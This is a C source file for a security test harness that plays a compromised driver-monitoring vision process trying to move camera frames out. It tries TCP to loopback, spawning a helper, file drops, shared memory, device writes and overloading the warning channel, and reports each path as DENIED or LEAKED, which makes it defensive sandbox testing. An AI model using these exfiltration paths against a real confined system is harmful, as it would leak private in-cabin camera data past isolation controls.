/*
 * exfil: what a COMPROMISED vision process tries, to push frames out.
 * Run as `on -T vision_t -u 102:102 exfil <mode>` (secure) or as uid 102 with no
 * policy (naive). It legitimately reads a frame first, as visiond can.
 *
 *   exfil listen PORT        helper (infotainment side): accept one TCP connection
 *   exfil all PORT           try every outward path below
 *
 * Output: "EXFIL <name> <DENIED|LEAKED|ALLOWED|NONE> <detail>"
 * SPDX-License-Identifier: Apache-2.0
 */
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <spawn.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <unistd.h>
#include <sys/mman.h>
#include <secpol/secpol.h>
#include "../common/dms.h"
#include "../common/jail.h"

static uint8_t frame[DMS_FRAME_BYTES];
static int n_denied, n_leaked;

static void res(const char *n, const char *r, const char *fmt, const char *a, const char *b)
{
    printf("EXFIL %-16s %-8s ", n, r);
    printf(fmt, a, b);
    printf("\n");
    fflush(stdout);
    if (!strcmp(r, "DENIED")) n_denied++;
    if (!strcmp(r, "LEAKED")) n_leaked++;
}

static int do_listen(int port)
{
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) { printf("LISTEN socket: %s\n", strerror(errno)); return 1; }
    int one = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
    struct sockaddr_in a = { .sin_family = AF_INET, .sin_port = htons((uint16_t)port) };
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(s, (void *)&a, sizeof a) || listen(s, 1)) { printf("LISTEN bind: %s\n", strerror(errno)); return 1; }
    printf("LISTEN ready on 127.0.0.1:%d\n", port);
    fflush(stdout);
    for (;;) {
        int c = accept(s, NULL, NULL);
        if (c < 0) continue;
        long tot = 0;
        ssize_t r;
        static uint8_t b[4096];
        while ((r = read(c, b, sizeof b)) > 0) tot += r;
        printf("LISTEN received %ld bytes from a peer\n", tot);
        fflush(stdout);
        close(c);
    }
}

int main(int argc, char **argv)
{
    if (argc >= 3 && !strcmp(argv[1], "listen")) return do_listen(atoi(argv[2]));
    int port = argc >= 3 ? atoi(argv[2]) : 5570;
    const char *cam_path = DMS_CAM_PATH, *warn_path = DMS_WARN_PATH;
    /* --jail DIR: start from where visiond is after its own init (jailed), as
       code that compromised visiond would be */
    if (argc >= 5 && !strcmp(argv[3], "--jail") && jail_into(argv[4], "exfil")) {
        cam_path = "/cam0"; warn_path = "/warn";
        printf("EXFIL: jailed into %s like visiond\n", argv[4]);
    }

    printf("EXFIL: uid=%d type=%u — compromised vision code trying to get frames out\n",
           getuid(), secpol_type_id());
    int fd = open(cam_path, O_RDONLY);
    if (fd < 0 || read(fd, frame, sizeof frame) != (ssize_t)sizeof frame) {
        printf("EXFIL precondition FAILED: cannot read a frame (%s)\n", strerror(errno));
        return 1;
    }
    close(fd);
    printf("EXFIL precondition ok: holding one %dx%d frame\n", DMS_W, DMS_H);

    /* 1. network */
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) res("net_socket", "DENIED", "socket(): %s%s", strerror(errno), "");
    else {
        struct sockaddr_in a = { .sin_family = AF_INET, .sin_port = htons((uint16_t)port) };
        a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        if (connect(s, (void *)&a, sizeof a) != 0) res("net_socket", "DENIED", "connect(): %s%s", strerror(errno), "");
        else if (write(s, frame, sizeof frame) == (ssize_t)sizeof frame) res("net_socket", "LEAKED", "sent a frame over TCP%s%s", "", "");
        else res("net_socket", "DENIED", "send: %s%s", strerror(errno), "");
        close(s);
    }

    /* 2. spawn a helper (a shell could do anything) */
    pid_t c;
    char *av[] = { "/proc/boot/echo", "helper-ran", NULL };
    int e = posix_spawn(&c, av[0], NULL, NULL, av, NULL);
    if (e != 0) res("spawn_helper", "DENIED", "posix_spawn: %s%s", strerror(e), "");
    else { int st; waitpid(c, &st, 0); res("spawn_helper", "LEAKED", "spawned %s%s", av[0], " (a helper could carry frames anywhere)"); }

    /* 3. drop a frame where infotainment root could pick it up */
    const char *drops[] = { "/dev/shmem/cl-frame", "/tmp/cl-frame" };
    for (int i = 0; i < 2; i++) {
        char nm[32];
        snprintf(nm, sizeof nm, "file_drop%d", i);
        int f = open(drops[i], O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (f < 0) { res(nm, "DENIED", "open(%s): %s", drops[i], strerror(errno)); continue; }
        ssize_t w = write(f, frame, sizeof frame);
        close(f);
        if (w == (ssize_t)sizeof frame) res(nm, "LEAKED", "wrote a frame to %s%s", drops[i], "");
        else res(nm, "DENIED", "write %s: %s", drops[i], strerror(errno));
    }

    /* 4. named shared memory */
    int m = shm_open("/cl-frame-shm", O_RDWR | O_CREAT, 0644);
    if (m < 0) res("shm_open", "DENIED", "shm_open: %s%s", strerror(errno), "");
    else {
        if (ftruncate(m, sizeof frame) == 0) {
            void *p = mmap(NULL, sizeof frame, PROT_READ | PROT_WRITE, MAP_SHARED, m, 0);
            if (p != MAP_FAILED) { memcpy(p, frame, sizeof frame); munmap(p, sizeof frame); res("shm_open", "LEAKED", "published a frame as %s%s", "/cl-frame-shm", ""); }
            else res("shm_open", "DENIED", "mmap: %s%s", strerror(errno), "");
        } else res("shm_open", "DENIED", "ftruncate: %s%s", strerror(errno), "");
        close(m);
    }

    /* 5. open a device other than ours: the console, a second serial port */
    const char *devs[] = { "/dev/ser1", "/dev/ser2", "/dev/dms/status" };
    for (int i = 0; i < 3; i++) {
        char nm[32];
        snprintf(nm, sizeof nm, "open_dev%d", i);
        int f = open(devs[i], O_WRONLY);
        if (f < 0) res(nm, "DENIED", "open(%s): %s", devs[i], strerror(errno));
        else { close(f); res(nm, "LEAKED", "opened %s for writing%s", devs[i], ""); }
    }

    /* 6. the legitimate channel refuses anything but one byte 0..3 */
    int w = open(warn_path, O_WRONLY);
    if (w < 0) res("warn_bulk", "DENIED", "open(%s): %s", warn_path, strerror(errno));
    else {
        ssize_t r = write(w, frame, 256);
        if (r > 0) res("warn_bulk", "LEAKED", "pushed %s bytes through the warning channel%s", "256", "");
        else res("warn_bulk", "DENIED", "warnd refused a 256-byte report: %s%s", strerror(errno), "");
        close(w);
    }

    printf("EXFIL SUMMARY leaked=%d denied=%d\n", n_leaked, n_denied);
    return 0;
}
